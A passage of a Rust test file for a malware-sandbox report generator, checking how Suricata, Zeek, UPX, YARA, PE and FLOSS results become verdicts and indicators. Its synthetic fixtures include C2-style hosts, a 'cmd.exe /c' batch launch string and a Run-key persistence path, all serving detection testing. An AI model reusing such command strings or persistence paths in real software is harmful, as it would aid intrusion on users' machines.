    assert_eq!(rows(&report, "suricata-tls")[0]["sni"], "c2.example.net");

    // Severity 2 at most: suspicious.
    let report = filtered(
        "suricata",
        suricata_doc(
            json!([suricata_alert(
                2,
                2_100_498,
                "203.0.113.7",
                "192.168.122.50"
            )]),
            json!([]),
        ),
    );
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(verdict.classification, Classification::Suspicious);
    assert_eq!(verdict.score, Some(50));

    // No alerts: no verdict, no alerts section; a failed run is a diagnostic.
    let report = filtered(
        "suricata",
        suricata_doc(json!([]), json!(["suricata exited with 1: bad pcap"])),
    );
    assert!(report.verdict.is_none());
    assert!(
        report
            .summary
            .as_deref()
            .unwrap()
            .starts_with("No Suricata alerts")
    );
    assert!(report.sections.iter().all(|s| s.id != "suricata-alerts"));
    assert!(has_note(
        section(&report, "suricata-errors"),
        "did not finish"
    ));
}

#[test]
fn zeek_filter_produces_a_report() {
    let doc = json!({
        "zeek_version": "9.0.2",
        "conn": [{"id.orig_h": "192.168.122.50", "id.resp_h": "203.0.113.7", "id.resp_p": 80,
                  "proto": "tcp", "service": "http", "duration": 0.007, "orig_bytes": 63, "resp_bytes": 104},
                 {"id.orig_h": "192.168.122.50", "id.resp_h": "203.0.113.8", "id.resp_p": 4444,
                  "proto": "tcp", "service": null, "duration": null, "orig_bytes": null, "resp_bytes": null}],
        "conn_total": 7,
        "dns": [{"query": "evil.example.com", "qtype_name": "A", "rcode_name": "NOERROR",
                 "answers": ["203.0.113.7"]}],
        "http": [{"host": "evil.example.com", "uri": "/cmd", "method": "GET", "status_code": 200,
                  "user_agent": "test"}],
        "ssl": [{"server_name": "c2.example.net", "version": "TLSv12", "validation_status": "ok"}],
        "files": [{"mime_type": "text/plain", "sha256": "5e".repeat(32), "filename": null, "total_bytes": 39}],
        "errors": []
    });
    let report = filtered("zeek", doc);
    assert_eq!(
        report.summary.as_deref(),
        Some("7 connections, 1 DNS names, 1 HTTP requests, 1 TLS sessions, 1 files")
    );
    assert!(report.verdict.is_none(), "zeek never judges");
    let indicators = indicator_pairs(&report);
    assert_eq!(
        indicators,
        [
            ("network.domain".into(), "c2.example.net"),
            ("network.domain".into(), "evil.example.com"),
            ("network.url".into(), "http://evil.example.com/cmd")
        ]
    );
    assert!(has_note(
        section(&report, "zeek-overview"),
        "only the 2 largest"
    ));
    let conn = rows(&report, "zeek-conn");
    assert_eq!(conn[0]["resp"], "203.0.113.7");
    assert_eq!(conn[0]["port"], 80);
    assert_eq!(conn[1]["service"], "");
    assert_eq!(rows(&report, "zeek-dns")[0]["answers"], "203.0.113.7");
    assert_eq!(
        rows(&report, "zeek-http")[0]["url"],
        "http://evil.example.com/cmd"
    );
    assert_eq!(rows(&report, "zeek-ssl")[0]["validation_status"], "ok");
    assert_eq!(rows(&report, "zeek-files")[0]["total_bytes"], 39);
    assert!(report.sections.iter().all(|s| s.id != "zeek-errors"));
}

#[test]
fn upx_filter_produces_a_report() {
    let packed = json!({
        "tool": "upx", "version": "5.3.1", "file_name": "7zr.upx.exe", "size": 288256, "sha256": "aa".repeat(32),
        "packed": true, "format": "win32/pe", "uncompressed_size": 602624, "compressed_size": 288256,
        "ratio_percent": 47.83, "arch": "i386-win32.pe", "upx_format_version": 13, "method": 8,
        "method_name": "NRV2E_LE32", "level": 7, "filter": "0x26/0x16", "tested": true, "unpack_attempted": true,
        "unpacked": true, "unpacked_name": "7zr.upx.exe", "unpacked_size": 602624, "unpacked_sha256": "bb".repeat(32),
        "not_packed": false, "tampered": false,
        "markers": [{"marker": "UPX! magic", "detail": "0x3e0"}, {"marker": "UPX section names", "detail": "UPX0, UPX1"}],
        "messages": [], "warnings": []
    });
    let report = filtered("upx", packed);
    assert_eq!(
        report.summary.as_deref(),
        Some("UPX-packed win32/pe (NRV2E_LE32, 47.83% of 602624 bytes), unpacked")
    );
    assert!(report.verdict.is_none());
    assert!(report.indicators.is_empty());
    let overview = section(&report, "overview");
    let Block::Kv { pairs } = &overview.blocks[0] else {
        panic!("overview starts with kv");
    };
    let value = |key: &str| {
        pairs
            .iter()
            .find(|p| p.key == key)
            .map(|p| p.value.as_str())
    };
    assert_eq!(value("Method"), Some("NRV2E_LE32 (8)"));
    assert_eq!(value("Ratio"), Some("47.83%"));
    assert_eq!(value("Unpacked"), Some("yes"));
    assert!(matches!(
        &overview.blocks[1],
        Block::Callout {
            level: CalloutLevel::Info,
            ..
        }
    ));
    assert_eq!(rows(&report, "markers").len(), 2);
    assert!(!report.sections.iter().any(|s| s.id == "messages"));

    // Zeroed `UPX!` headers: UPX says "not packed" although the file carries UPX markers.
    let tampered = json!({
        "tool": "upx", "version": "5.3.1", "file_name": "true.upx-badmagic.elf", "size": 16460,
        "sha256": "cc".repeat(32), "packed": false, "format": "", "uncompressed_size": null, "compressed_size": null,
        "ratio_percent": null, "arch": "", "upx_format_version": null, "method": null, "method_name": "", "level": null,
        "filter": "", "tested": null, "unpack_attempted": false, "unpacked": false, "unpacked_name": null,
        "unpacked_size": null, "unpacked_sha256": null, "not_packed": true, "tampered": true,
        "markers": [{"marker": "$Info banner", "detail": "$Info: This file is packed with the UPX executable packer $"}],
        "messages": [{"step": "list", "exception": "NotPackedException", "message": "not packed by UPX"}],
        "warnings": []
    });
    let report = filtered("upx", tampered);
    assert_eq!(
        report.summary.as_deref(),
        Some("UPX markers but UPX cannot unpack: possibly tampered UPX headers")
    );
    let overview = section(&report, "overview");
    let Block::Callout { level, text } = &overview.blocks[1] else {
        panic!("tampered file gets a callout");
    };
    assert_eq!(*level, CalloutLevel::Warn);
    assert!(text.contains("does not recognise it as packed"));
    assert_eq!(
        rows(&report, "messages")[0]["exception"],
        "NotPackedException"
    );

    // Not packed, no markers: one-line summary, no callouts, no extra sections.
    let plain = json!({
        "tool": "upx", "version": "5.3.1", "file_name": "putty.exe", "size": 1706136, "sha256": "dd".repeat(32),
        "packed": false, "format": "", "uncompressed_size": null, "compressed_size": null, "ratio_percent": null,
        "arch": "", "upx_format_version": null, "method": null, "method_name": "", "level": null, "filter": "",
        "tested": null, "unpack_attempted": false, "unpacked": false, "unpacked_name": null, "unpacked_size": null,
        "unpacked_sha256": null, "not_packed": true, "tampered": false, "markers": [],
        "messages": [{"step": "list", "exception": "NotPackedException", "message": "not packed by UPX"}],
        "warnings": []
    });
    let report = filtered("upx", plain);
    assert_eq!(report.summary.as_deref(), Some("not packed by UPX"));
    assert_eq!(section(&report, "overview").blocks.len(), 1);
    assert!(!report.sections.iter().any(|s| s.id == "markers"));
}

#[test]
fn yara_filter_produces_a_report() {
    let file = |path: &str, status: &str, rules: u64, errors: serde_json::Value| json!({"path": path, "status": status, "rules": rules, "errors": errors, "warnings": []});
    let pattern = |id: &str, count: u64, matches: serde_json::Value| json!({"identifier": id, "count": count, "count_capped": false, "matches": matches});
    let hit = |offset: u64, xor_key: Option<u8>, preview: &str| {
        json!({
            "offset": offset, "offset_hex": format!("0x{offset:x}"), "length": 4,
            "xor_key": xor_key, "xor_key_hex": xor_key.map(|k| format!("0x{k:02x}")),
            "data_hex": "0b1e1c4a", "data_truncated": false,
            "preview": preview, "preview_encoding": "ascii"
        })
    };
    let doc = |matches: serde_json::Value| {
        json!({
            "yara_x_version": "1.25.0",
            "sample": {"path": "/in/k/a.exe", "size": 4096},
            "externals": {"filename": "a.exe", "filepath": "/in/k/a.exe", "extension": ".exe",
                          "filetype": "EXE", "owner": ""},
            "limits": {"max_matches_per_pattern": 10000, "max_match_details": 1,
                       "max_data_bytes": 64, "timeout_secs": 240},
            "ruleset": {
                "root": "signature-base-a09dc48", "files_total": 3, "files_compiled": 2,
                "files_partial": 1, "files_failed": 0, "rules": 3, "warnings": 1,
                "modules": ["pe"],
                "files": [
                    file("yara/apt_x.yar", "compiled", 1, json!([])),
                    {
                        "path": "yara/gen.yar", "status": "compiled", "rules": 1, "errors": [],
                        "warnings": [{"code": "text_as_hex", "title": "hex pattern could be text",
                                      "line": 7, "column": 3, "message": "warning[text_as_hex]"}]
                    },
                    file("yara/magic.yar", "partial", 1, json!([{
                        "code": "E010", "title": "unknown module `magic`", "line": 1, "column": 1,
                        "message": "error[E010]: unknown module `magic`"
                    }]))
                ]
            },
            "timing": {"compile_secs": 6.3, "scan_secs": 0.04},
            "matches": matches
        })
    };
    let viper = json!({
        "identifier": "MAL_Viper", "namespace": "yara/apt_x.yar", "tags": ["FILE"], "score": 85,
        "metadata": [
            {"key": "description", "value": "Detects Viper"}, {"key": "author", "value": "NCSC"},
            {"key": "score", "value": 85}, {"key": "family", "value": "LINE VIPER"},
            {"key": "hash", "value": "aa"}, {"key": "hash", "value": "bb"}
        ],
        "patterns": [
            pattern("$x1", 3, json!([hit(16, Some(46), "%02d")])),
            pattern("$x2", 0, json!([]))
        ]
    });
    let unscored = json!({
        "identifier": "SUSP_Thing", "namespace": "yara/gen.yar", "tags": [], "score": null,
        "metadata": [{"key": "description", "value": "Suspicious thing"}],
        "patterns": [pattern("$s", 1, json!([hit(32, None, "MZ..")]))]
    });

    let report = filtered("yara", doc(json!([viper, unscored.clone()])));
    assert_eq!(
        report.summary.as_deref(),
        Some("2 YARA rules matched (max score 85), 3 rules from 3 files, 1 rule files skipped")
    );
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(
        verdict.classification,
        malbox::report::Classification::Malicious
    );
    assert_eq!(verdict.score, Some(85));
    assert_eq!(verdict.confidence, Some(malbox::report::Confidence::Medium));
    assert_eq!(verdict.labels, ["LINE VIPER"]);
    let indicators: Vec<_> = report
        .indicators
        .iter()
        .map(|i| {
            (
                i.kind.to_string(),
                i.value.as_str(),
                i.context.as_deref().unwrap_or(""),
            )
        })
        .collect();
    assert!(indicators.contains(&(
        "detection.yara_rule".into(),
        "MAL_Viper",
        "yara/apt_x.yar: Detects Viper"
    )));
    assert!(indicators.contains(&(
        "attribution.family".into(),
        "LINE VIPER",
        "YARA rule MAL_Viper (yara/apt_x.yar)"
    )));
    assert_eq!(indicators.len(), 3);

    assert_eq!(report.sections[0].id, "overview");
    let callouts: Vec<_> = report.sections[0]
        .blocks
        .iter()
        .filter_map(|b| match b {
            Block::Callout { level, text } => Some((*level, text.as_str())),
            _ => None,
        })
        .collect();
    // One callout per match at the verdict's level for its score; rule-set
    // problems and truncation are notes.
    assert_eq!(
        &callouts[..2],
        [
            (
                CalloutLevel::Error,
                "YARA rule MAL_Viper (score 85): Detects Viper"
            ),
            (CalloutLevel::Warn, "YARA rule SUSP_Thing: Suspicious thing"),
        ]
    );
    assert!(
        callouts[2..]
            .iter()
            .all(|(level, _)| *level == CalloutLevel::Note)
    );
    assert!(callouts[2].1.contains("yara/magic.yar"));
    assert!(
        callouts[3]
            .1
            .contains("1 patterns matched more than 1 times")
    );

    let matches = rows(&report, "matches");
    assert_eq!(matches.len(), 2);
    assert_eq!(
        matches[0],
        json!({
            "rule": "MAL_Viper", "namespace": "yara/apt_x.yar", "tags": "FILE", "score": 85,
            "description": "Detects Viper", "author": "NCSC", "date": "", "reference": "",
            "patterns": 1, "hits": 3
        })
    );
    // Per-pattern counts, then per-match details.
    assert_eq!(rows(&report, "match-details").len(), 3);
    let Block::Table { rows: details, .. } = &section(&report, "match-details").blocks[1] else {
        panic!("match detail table");
    };
    assert_eq!(details[0]["offset"], "0x10");
    assert_eq!(details[0]["xor_key"], "0x2e");
    assert_eq!(details[1]["xor_key"], "");
    // Duplicate metadata keys are all kept; numbers are shown as text.
    let meta = rows(&report, "metadata");
    assert_eq!(meta.len(), 7);
    assert!(meta.contains(&json!({"rule": "MAL_Viper", "key": "score", "value": "85"})));
    assert_eq!(meta.iter().filter(|r| r["key"] == "hash").count(), 2);
    assert_eq!(
        rows(&report, "skipped-rule-files"),
        [
            json!({"file": "yara/magic.yar", "status": "partial", "rules": 1,
                "errors": "E010 unknown module `magic` (line 1:1)"})
        ]
    );
    assert_eq!(rows(&report, "compiler-warnings").len(), 1);
    let raw = report.raw.as_ref().expect("raw");
    assert!(raw.get("matches").is_none() && raw["ruleset"].get("files").is_none());
    assert_eq!(raw["ruleset"]["rules"], 3);

    // Matches without a `score` meta: suspicious with low confidence.
    let report = filtered("yara", doc(json!([unscored])));
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(
        verdict.classification,
        malbox::report::Classification::Suspicious
    );
    assert_eq!(
        (verdict.score, verdict.confidence),
        (None, Some(malbox::report::Confidence::Low))
    );

    // No matches: no verdict, no match sections.
    let report = filtered("yara", doc(json!([])));
    assert!(report.verdict.is_none() && report.indicators.is_empty());
    assert!(
        report
            .summary
            .as_deref()
            .unwrap()
            .starts_with("No YARA rule matches")
    );
    assert!(
        !report
            .sections
            .iter()
            .any(|s| s.id == "matches" || s.id == "metadata")
    );
}

#[test]
fn pe_filter_produces_a_report() {
    // Shaped like real `pe-report` output (built key by key: one json! would
    // exceed the macro recursion limit).
    let mut pe = serde_json::Map::new();
    pe.insert(
        "tool".into(),
        json!({
            "name": "pe-report",
            "pefile": "2024.8.26",
            "cryptography": "44.0.2"
        }),
    );
    pe.insert(
        "file".into(),
        json!({
            "name": "evil.dll",
            "size": 16384,
            "md5": "0673fca154b47e4158269b4eadd23689",
            "sha1": "0456c056dfb21549163a48c2e9b10dd572c9924f",
            "sha256": "d01fdb5aae8f112526040a39b0bfb9e27d813003178645e65f8d1cfdb2a26c87",
            "entropy": 6.9262
        }),
    );
    pe.insert(
        "type".into(),
        json!({
            "format": "PE32+",
            "is_dll": true,
            "is_exe": false,
            "is_driver": false,
            "is_dotnet": false,
            "subsystem": "WINDOWS_GUI",
            "description": "PE32+ DLL (WINDOWS_GUI)"
        }),
    );
    pe.insert(
        "hashes".into(),
        json!({
            "imphash": "b15607f10222dbea8c0557d3f0e79457",
            "exphash": null,
            "rich_header_hash": null
        }),
    );
    pe.insert(
        "headers".into(),
        json!({
            "dos": {
                "e_magic": 23117,
                "e_lfanew": 120
            },
            "nt_signature": "0x4550",
            "file": {
                "machine": "0x8664",
                "machine_name": "AMD64",
                "number_of_sections": 1,
                "timestamp": 1786686963,
                "timestamp_utc": "2026-08-14T05:56:03Z",
                "characteristics": "0x2022",
                "characteristics_flags": [
                    "EXECUTABLE_IMAGE",
                    "LARGE_ADDRESS_AWARE",
                    "DLL"
                ]
            },
            "optional": {
                "magic": "0x20b",
                "linker_version": "14.0",
                "entry_point": "0x1000",
                "entry_point_section": "UPX1",
                "image_base": "0x180000000",
                "checksum": "0x0",
                "checksum_computed": "0x8c1d",
                "checksum_valid": false,
                "subsystem": 2,
                "subsystem_name": "WINDOWS_GUI",
                "dll_characteristics": "0x140",
                "dll_characteristics_flags": [
                    "DYNAMIC_BASE",
                    "NX_COMPAT"
                ],
                "size_of_stack_reserve": 1048576
            }
        }),
    );
    pe.insert(
        "data_directories".into(),
        json!([
            {
                "index": 0,
                "name": "EXPORT",
                "rva": "0x2000",
                "size": 120,
                "present": true,
                "section": "UPX1"
            },
            {
                "index": 1,
                "name": "IMPORT",
                "rva": "0x0",
                "size": 0,
                "present": false,
                "section": null
            },
            {
                "index": 4,
                "name": "SECURITY",
                "rva": "0x3000",
                "size": 1024,
                "present": true,
                "section": null
            }
        ]),
    );
    pe.insert(
        "sections".into(),
        json!([
            {
                "index": 0,
                "name": "UPX1",
                "name_raw": "5550583100000000",
                "virtual_address": "0x1000",
                "virtual_size": 8192,
                "raw_offset": "0x400",
                "raw_size": 4096,
                "raw_end_beyond_file": false,
                "characteristics": "0xe0000020",
                "characteristics_flags": [
                    "CNT_CODE",
                    "MEM_EXECUTE",
                    "MEM_READ",
                    "MEM_WRITE"
                ],
                "permissions": "rwx",
                "entropy": 7.91,
                "md5": "29b13d722ae4347b55bc34db7056af1d",
                "sha256": "67915bdf0721ed552fff5c644f55a1a55b61f9ba2b98ec5f1f32b6274a6d5811"
            }
        ]),
    );
    pe.insert(
        "imports".into(),
        json!([
            {
                "dll": "KERNEL32.dll",
                "delay_load": false,
                "timestamp": 0,
                "functions": [
                    {
                        "name": "LoadLibraryA",
                        "ordinal": null,
                        "hint": 0,
                        "iat_address": "0x180003000",
                        "bound": null
                    },
                    {
                        "name": null,
                        "ordinal": 17,
                        "hint": null,
                        "iat_address": "0x180003008",
                        "bound": null
                    }
                ]
            },
            {
                "dll": "USER32.dll",
                "delay_load": true,
                "timestamp": 0,
                "functions": [
                    {
                        "name": "MessageBoxW",
                        "ordinal": null,
                        "hint": 3,
                        "iat_address": "0x180003100",
                        "bound": null
                    }
                ]
            }
        ]),
    );
    pe.insert("bound_imports".into(), json!([]));
    pe.insert(
        "exports".into(),
        json!({
            "dll_name": "evil.dll",
            "timestamp": 0,
            "timestamp_utc": "1970-01-01T00:00:00Z",
            "version": "0.0",
            "ordinal_base": 1,
            "number_of_functions": 2,
            "number_of_names": 2,
            "functions": [
                {
                    "ordinal": 1,
                    "name": "DllRegisterServer",
                    "rva": "0x1100",
                    "section": "UPX1",
                    "forwarder": null
                },
                {
                    "ordinal": 2,
                    "name": "Forwarded",
                    "rva": "0x2050",
                    "section": "UPX1",
                    "forwarder": "NTDLL.RtlFoo"
                }
            ]
        }),
    );
    pe.insert(
        "resources".into(),
        json!([
            {
                "type": "RCDATA",
                "type_id": 10,
                "name": 101,
                "language_id": 1033,
                "language": "ENGLISH",
                "sublanguage": "ENGLISH_US",
                "codepage": 0,
                "rva": "0x5000",
                "offset": "0x2400",
                "size": 512,
                "entropy": 3.2,
                "md5": "12224957608b54189215ba4941ad046b",
                "sha256": "c146a0644f427a37f9b02ac7f6223cf7ff4fdeae16f8f74fd4e45f87dcd8e407",
                "magic": "MZ (PE/DOS executable)",
                "truncated": false
            }
        ]),
    );
    pe.insert(
        "version_info".into(),
        json!({
            "strings": [
                {
                    "lang_codepage": "040904B0",
                    "entries": {
                        "CompanyName": "ACME",
                        "InternalName": "evil",
                        "OriginalFilename": "evil.dll"
                    }
                }
            ],
            "translations": [
                "0x0409 0x04b0"
            ],
            "fixed": {
                "signature": "0xfeef04bd",
                "file_version": "1.2.3.4"
            }
        }),
    );
    pe.insert(
        "debug".into(),
        json!([
            {
                "type": 2,
                "type_name": "CODEVIEW",
                "timestamp": 1786686963,
                "timestamp_utc": "2026-08-14T05:56:03Z",
                "version": "0.0",
                "size": 40,
                "rva": "0x2100",
                "offset": "0x1500",
                "codeview": "RSDS (PDB 7.0)",
                "pdb_path": "C:\\build\\evil.pdb",
                "guid": "018f5640-2698-4960-a311-2ca1026ac606",
                "age": 1
            }
        ]),
    );
    pe.insert(
        "tls".into(),
        json!({
            "start_address_of_raw_data": "0x0",
            "end_address_of_raw_data": "0x0",
            "address_of_index": "0x180004000",
            "address_of_callbacks": "0x180002200",
            "size_of_zero_fill": 0,
            "characteristics": "0x0",
            "callbacks": [
                {
                    "va": "0x180001200",
                    "rva": "0x1200",
                    "section": "UPX1"
                }
            ]
        }),
    );
    pe.insert("rich_header".into(), json!(null));
    pe.insert("load_config".into(), json!(null));
    pe.insert("dotnet".into(), json!(null));
    pe.insert("authenticode".into(), json!({
        "present": true,
        "verified": false,
        "note": "signature and certificate chain are NOT verified; only the Authenticode digest is compared with the file",
        "offset": "0x3000",
        "size": 1024,
        "within_file": true,
        "at_end_of_file": true,
        "signatures": [
            {
                "offset": "0x3000",
                "length": 1024,
                "revision": "0x200",
                "certificate_type": 2,
                "certificate_type_name": "PKCS_SIGNED_DATA",
                "content_type": "1.3.6.1.4.1.311.2.1.4",
                "digest_algorithm": "sha256",
                "digest": "aa",
                "digest_computed": "bb",
                "digest_matches": false,
                "signer_issuer_serial": "0x1",
                "signer_digest_algorithm": "sha256",
                "signing_time": "2026-01-01T00:00:00Z",
                "signer_subject": "CN=Evil Corp",
                "signer_sha1": "1111111111111111111111111111111111111111"
            }
        ],
        "certificates": [
            {
                "role": "signer",
                "subject": "CN=Evil Corp",
                "issuer": "CN=Evil CA",
                "serial": "0x1",
                "version": "v3",
                "not_before": "2025-01-01T00:00:00Z",
                "not_after": "2027-01-01T00:00:00Z",
                "expired_now": false,
                "self_issued": false,
                "sha1": "1111111111111111111111111111111111111111",
                "sha256": "2222222222222222222222222222222222222222222222222222222222222222",
                "signature_algorithm": "sha256",
                "public_key": "RSA",
                "public_key_bits": 2048,
                "is_ca": false,
                "extended_key_usage": [
                    "code_signing"
                ]
            }
        ],
        "errors": []
    }));
    pe.insert(
        "overlay".into(),
        json!({
            "offset": "0x3000",
            "size": 1024,
            "entropy": 7.6,
            "md5": "bb61518811662530bdfeee62ea17a8f9",
            "sha256": "c146a0644f427a37f9b02ac7f6223cf7ff4fdeae16f8f74fd4e45f87dcd8e407",
            "magic": null,
            "contains_signature": true,
            "size_excluding_signature": 0,
            "magic_excluding_signature": null
        }),
    );
    pe.insert(
        "suspicious_imports".into(),
        json!([
            {
                "group": "dynamic API resolution",
                "functions": [
                    "KERNEL32.dll!LoadLibraryA"
                ]
            }
        ]),
    );
    pe.insert("warnings".into(), json!([]));
    pe.insert(
        "anomalies".into(),
        json!([
            {
                "id": "nonstandard_section",
                "severity": "low",
                "description": "non-standard section name 'UPX1'"
            },
            {
                "id": "tls_callbacks",
                "severity": "medium",
                "description": "1 TLS callback(s) run before the entry point"
            },
            {
                "id": "wx_section",
                "severity": "high",
                "description": "section 'UPX1' is writable and executable"
            }
        ]),
    );
    pe.insert(
        "entry_point_bytes".into(),
        json!({"rva": "0x1000", "offset": "0x400", "size": 4, "bytes_b64": "VYvsUQ=="}),
    );
    pe.insert(
        "overlay_bytes".into(),
        json!({"offset": "0x3000", "size": 2, "bytes_b64": "TVo="}),
    );
    pe.insert("errors".into(), json!([]));
    let report = filtered("pe", serde_json::Value::Object(pe));
    // Entry point and overlay bytes are hex dumps at their file offsets;
    // long listings start collapsed.
    assert!(matches!(
        section(&report, "entry-point").blocks[..],
        [Block::Kv { .. }, Block::Hex { offset: 0x400, .. }]
    ));
    assert!(
        section(&report, "overlay")
            .blocks
            .iter()
            .any(|b| matches!(b, Block::Hex { offset: 0x3000, bytes_b64 } if bytes_b64 == "TVo="))
    );
    assert!(section(&report, "imports").collapsed && !section(&report, "sections").collapsed);
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "PE32+ DLL (WINDOWS_GUI), 1 sections, 3 imports, 2 exports, signed by CN=Evil Corp \
             (not verified, digest MISMATCH), 3 anomalies (1 high)"
        )
    );
    // Heuristic anomalies never become a verdict.
    assert!(report.verdict.is_none());

    // Overview: high -> warn callout (suspicious), medium -> info callout
    // (notable), all in a table ordered by severity.
    let overview = section(&report, "overview");
    assert!(matches!(&overview.blocks[0], Block::Kv { pairs }
        if pairs.iter().any(|p| p.key == "Imphash" && p.value == "b15607f10222dbea8c0557d3f0e79457" && p.mono)));
    assert!(
        matches!(&overview.blocks[1], Block::Callout { level: CalloutLevel::Warn, text }
        if text == "section 'UPX1' is writable and executable")
    );
    assert!(
        matches!(&overview.blocks[2], Block::Callout { level: CalloutLevel::Info, text }
        if text.starts_with("1 TLS callback"))
    );
    let anomalies = rows(&report, "overview");
    let severities: Vec<_> = anomalies
        .iter()
        .map(|r| r["severity"].as_str().unwrap())
        .collect();
    assert_eq!(severities, ["high", "medium", "low"]);

    // One row per imported function, ordinal-only imports named by ordinal,
    // delay-load imports marked.
    let imports = rows(&report, "imports");
    assert_eq!(imports.len(), 3);
    assert!(imports.contains(
        &json!({"dll": "KERNEL32.dll", "function": "ordinal 17", "ordinal": 17,
        "hint": null, "iat_address": "0x180003008", "delay_load": false})
    ));
    assert!(
        imports
            .iter()
            .any(|r| r["function"] == "MessageBoxW" && r["delay_load"] == true)
    );
    let exports = rows(&report, "exports");
    assert!(exports.contains(
        &json!({"ordinal": 2, "name": "Forwarded", "rva": "0x2050", "section": "UPX1",
        "forwarder": "NTDLL.RtlFoo"})
    ));
    assert_eq!(
        rows(&report, "resources")[0]["magic"],
        "MZ (PE/DOS executable)"
    );
    assert_eq!(rows(&report, "debug")[0]["pdb_path"], "C:\\build\\evil.pdb");
    assert_eq!(rows(&report, "tls")[0]["rva"], "0x1200");
    let signature = section(&report, "signature");
    assert!(has_note(signature, "NOT verified"));
    assert_eq!(rows(&report, "signature")[0]["digest_matches"], "false");
    for absent in ["rich-header", "dotnet", "load-config", "warnings"] {
        assert!(
            report.sections.iter().all(|s| s.id != absent),
            "{absent} should be omitted"
        );
    }

    let mut indicators: Vec<_> = report
        .indicators
        .iter()
        .map(|i| format!("{}={}", i.kind.as_str(), i.value))
        .collect();
    indicators.sort();
    assert_eq!(
        indicators,
        [
            "file.cert.subject=CN=Evil Corp",
            "file.cert.thumbprint=1111111111111111111111111111111111111111",
            "file.cert.thumbprint=2222222222222222222222222222222222222222222222222222222222222222",
            "file.name=evil",
            "file.name=evil.dll",
            "file.pe.export=DllRegisterServer",
            "file.pe.export=Forwarded",
            "file.pe.imphash=b15607f10222dbea8c0557d3f0e79457",
            "file.pe.pdb_path=C:\\build\\evil.pdb",
        ]
    );
    assert_eq!(
        report.raw.as_ref().unwrap()["hashes"]["imphash"],
        "b15607f10222dbea8c0557d3f0e79457"
    );

    // A badly damaged PE: every optional part is null.
    let mut broken = serde_json::Map::new();
    broken.insert(
        "tool".into(),
        json!({
            "name": "pe-report",
            "pefile": "2024.8.26",
            "cryptography": "44.0.2"
        }),
    );
    broken.insert(
        "file".into(),
        json!({
            "name": "broken.exe",
            "size": 300,
            "md5": "0673fca154b47e4158269b4eadd23689",
            "sha1": "0456c056dfb21549163a48c2e9b10dd572c9924f",
            "sha256": "d01fdb5aae8f112526040a39b0bfb9e27d813003178645e65f8d1cfdb2a26c87",
            "entropy": 2.1
        }),
    );
    broken.insert(
        "type".into(),
        json!({
            "format": "PE32",
            "is_dll": false,
            "is_exe": true,
            "is_driver": false,
            "is_dotnet": false,
            "subsystem": "WINDOWS_CUI",
            "description": "PE32 executable (WINDOWS_CUI)"
        }),
    );
    broken.insert(
        "hashes".into(),
        json!({
            "imphash": null,
            "exphash": null,
            "rich_header_hash": null
        }),
    );
    broken.insert("headers".into(), json!(null));
    broken.insert("data_directories".into(), json!(null));
    broken.insert("sections".into(), json!(null));
    broken.insert("imports".into(), json!(null));
    broken.insert("bound_imports".into(), json!(null));
    broken.insert("exports".into(), json!(null));
    broken.insert("resources".into(), json!(null));
    broken.insert("version_info".into(), json!(null));
    broken.insert("debug".into(), json!(null));
    broken.insert("tls".into(), json!(null));
    broken.insert("rich_header".into(), json!(null));
    broken.insert("load_config".into(), json!(null));
    broken.insert("dotnet".into(), json!(null));
    broken.insert("authenticode".into(), json!(null));
    broken.insert("overlay".into(), json!(null));
    broken.insert("suspicious_imports".into(), json!([]));
    broken.insert(
        "warnings".into(),
        json!(["Error parsing section 0. SizeOfRawData is larger than file."]),
    );
    broken.insert(
        "anomalies".into(),
        json!([
            {
                "id": "parse_errors",
                "severity": "medium",
                "description": "1 part(s) of the file could not be parsed"
            }
        ]),
    );
    broken.insert(
        "errors".into(),
        json!(["headers: AttributeError: 'PE' object has no attribute 'OPTIONAL_HEADER'"]),
    );
    let broken = filtered("pe", serde_json::Value::Object(broken));
    assert_eq!(
        broken.summary.as_deref(),
        Some(
            "PE32 executable (WINDOWS_CUI), 0 sections, 0 imports, 0 exports, unsigned, 1 anomalies (0 high)"
        )
    );
    let ids: Vec<_> = broken.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["overview", "warnings"]);
    assert!(has_note(
        section(&broken, "overview"),
        "Parse error: headers:"
    ));
    assert_eq!(rows(&broken, "warnings").len(), 2);
    assert!(broken.indicators.is_empty());
}

#[test]
fn floss_filter_produces_a_report() {
    let floss = json!({
        "metadata": {
            "file_path": "/in/k/x.exe", "version": "3.2.0", "imagebase": 4194304, "min_length": 4,
            "runtime": {
                "start_date": "2026-12-05T10:00:00.123456", "total": 12.3456, "vivisect": 5.1,
                "find_features": 1.2, "static_strings": 0.3, "language_strings": 0,
                "stack_strings": 2.2, "decoded_strings": 3.3, "tight_strings": 0.1
            },
            "language": "unknown", "language_version": "unknown", "language_selected": ""
        },
        "analysis": {
            "enable_static_strings": true, "enable_stack_strings": true,
            "enable_tight_strings": true, "enable_decoded_strings": true,
            "functions": {
                "discovered": 120, "library": 7, "analyzed_stack_strings": 100,
                "analyzed_tight_strings": 2, "analyzed_decoded_strings": 3,
                "decoding_function_scores": {
                    "4198400": {"score": 0.91, "xrefs_to": 4},
                    "4198656": {"score": 0.5, "xrefs_to": 1}
                }
            }
        },
        "strings": {
            "stack_strings": [{
                "function": 4198400, "string": "cmd.exe /c C:\\Windows\\Temp\\a.bat", "encoding": "ASCII",
                "program_counter": 4198500, "stack_pointer": 1245000, "original_stack_pointer": 1245100,
                "offset": 100, "frame_offset": 40
            }],
            "tight_strings": [{
                "function": 4198656, "string": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                "encoding": "UTF-16LE", "program_counter": 4198700, "stack_pointer": 1245000,
                "original_stack_pointer": 1245100, "offset": 8, "frame_offset": 92
            }],
            "decoded_strings": [
                {"address": 4210688, "address_type": "GLOBAL", "string": "http://evil.example.com:8080/gate.php",
                 "encoding": "ASCII", "decoded_at": 4198999, "decoding_routine": 4198400},
                {"address": 4210788, "address_type": "HEAP", "string": "10.1.2.3",
                 "encoding": "ASCII", "decoded_at": 4198999, "decoding_routine": 4198400}
            ],
            "static_strings": [
                {"string": "FileVersion 1.2.3.4", "offset": 1024, "encoding": "UTF-16LE"},
                {"string": "1.2.3.4.5", "offset": 1100, "encoding": "ASCII"},
                {"string": "http://evil.example.com:8080/gate.php", "offset": 2048, "encoding": "ASCII"},
                {"string": "mail me: bob@example.org.", "offset": 3000, "encoding": "ASCII"},
                {"string": "\\\\server\\share\\f.txt", "offset": 3200, "encoding": "ASCII"},
